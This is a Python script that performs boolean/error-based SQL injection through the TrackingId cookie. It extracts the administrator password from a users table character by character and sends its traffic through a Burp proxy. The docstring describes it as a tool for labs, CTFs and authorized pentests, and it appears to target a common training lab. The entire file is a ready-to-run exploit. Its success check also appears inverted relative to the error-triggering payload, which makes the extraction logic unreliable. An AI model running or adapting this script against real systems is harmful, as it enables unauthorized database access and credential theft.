#!/usr/bin/env python3
"""
ClusterBomBool.py
Boolean-based SQLi extractor (cookie injection) for lab use.

Usage:
    python3 ClusterBomBool.py --url https://target.example --tracking TRACKINGID --session SESSIONID
Or interactively:
    python3 ClusterBomBool.py --url https://target.example

Notes:
 - Default proxy: 127.0.0.1:8080 (Burp). Override with --proxy.
 - Only use against authorized targets (labs/CTFs/authorized pentests).
"""
import argparse
import requests
import sys
import time

CHARSET = [chr(i) for i in range(32, 127)]
DEFAULT_TIMEOUT = 10.0

def probe_bool(url, tracking_base, session, position, char, proxy, timeout):
    # Example boolean payload (Postgres style). Adjust if backend differs.
    payload = f"{tracking_base}' OR (SELECT CASE WHEN (SUBSTRING((SELECT password FROM users WHERE username='administrator'),{position},1)='{char}') THEN to_char(1/0) ELSE 'a' END)--"
    cookies = {
        "TrackingId": payload,
        "session": session
    }
    proxies = {"http": proxy, "https": proxy} if proxy else None
    try:
        r = requests.get(url, cookies=cookies, proxies=proxies, timeout=timeout, allow_redirects=False)
        # Boolean-based detection may rely on different indicators; here we'll assume a different body length/status
        return (r.status_code < 500) and ("Welcome" in r.text or len(r.text) < 2000)
    except requests.exceptions.RequestException:
        return False

def find_value(args):
    url = args.url
    tracking = args.tracking
    session = args.session
    proxy = args.proxy
    timeout = args.timeout
    maxlen = args.maxlen

    discovered = ""
    for pos in range(1, maxlen+1):
        found = False
        for c in CHARSET:
            if probe_bool(url, tracking, session, pos, c, proxy, timeout):
                discovered += c
                print(f"[+] Position {pos} -> {c} (so far: {discovered})")
                found = True
                break
        if not found:
            print(f"[-] No char found at position {pos}. Assuming end of value.")
            break
    print("[*] Done. Result:", discovered)

def main():
    p = argparse.ArgumentParser(description="Boolean-based SQLi extractor (clusterbomb style)")
    p.add_argument("--url", required=True, help="Target URL (include path)")
    p.add_argument("--tracking", help="Base TrackingId value (without injection). If omitted, script will prompt.")
    p.add_argument("--session", help="Session cookie value. If omitted, script will prompt.")
    p.add_argument("--proxy", default="http://127.0.0.1:8080", help="Proxy for Burp (default: http://127.0.0.1:8080). Use empty string to disable.")
    p.add_argument("--timeout", type=float, default=DEFAULT_TIMEOUT, help="Request timeout in seconds")
    p.add_argument("--maxlen", type=int, default=30, help="Max length to extract")
    args = p.parse_args()

    if not args.tracking:
        args.tracking = input("TrackingId (base, without payload): ").strip()
    if not args.session:
        args.session = input("session cookie value: ").strip()
    if args.proxy.lower() in ("", "none", "no"):
        args.proxy = None
    find_value(args)

if __name__ == "__main__":
    main()
